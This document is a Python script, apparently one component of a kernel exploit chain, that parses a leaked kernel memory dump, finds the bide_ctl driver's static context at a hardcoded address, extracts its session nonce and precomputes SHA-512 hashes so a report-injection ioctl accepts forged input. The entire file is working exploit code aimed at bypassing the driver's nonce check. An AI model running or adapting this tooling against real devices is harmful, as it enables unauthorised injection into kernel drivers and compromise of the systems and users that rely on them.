#!/usr/bin/env python3
"""Extract bide_ctl.c's nonce and build a counter-hash table for ioctl 128.

bide_ctl_check_nonce() hashes `struct _ctl_globals ctx`'s bide_nonce_t:
  ctx       = 0xffffffc00162af18  (adrp ...162a000 + 0xf18)
  nonce     = ctx + 0x28          (session[64] + counter u64)
  hash      = SHA-512(session || counter_le64), compared with crypto_memneq

The exploit's [B] dump records 0x100 bytes for each static ctx candidate;
candidate 0 is vaoff 0x0162af18.  This writes N*64 bytes of hashes for
counters 0..N-1, which BIDE_IOCTL_INJECT_REPORT walks past ESTALE.

Usage: python3 -I tools/ctl_nonce.py /tmp/bide_ctx.bin /tmp/ctl_hashes.bin [N]
"""
import hashlib
import struct
import sys

CTX_VAOFF = 0x0162AF18  # bide_ctl.c static struct _ctl_globals ctx
NONCE_OFF = 0x28        # after struct mutex lock
N = int(sys.argv[3]) if len(sys.argv) > 3 else 256

data = open(sys.argv[1], "rb").read()
rec = None
for i in range(0, len(data) - 0x107, 0x108):
    idx, vaoff = struct.unpack("<II", data[i:i + 8])
    if vaoff == CTX_VAOFF:
        rec = data[i + 8:i + 0x108]
        break
if rec is None:
    sys.exit(f"ctl ctx 0x{CTX_VAOFF:08x} not found")

session = rec[NONCE_OFF:NONCE_OFF + 64]
counter = struct.unpack("<Q", rec[NONCE_OFF + 64:NONCE_OFF + 72])[0]
out = bytearray()
for c in range(N):
    out += hashlib.sha512(session + struct.pack("<Q", c)).digest()
open(sys.argv[2], "wb").write(out)

print(f"ctl counter = {counter}")
print(f"wrote {len(out)} bytes ({N} hashes) -> {sys.argv[2]}")
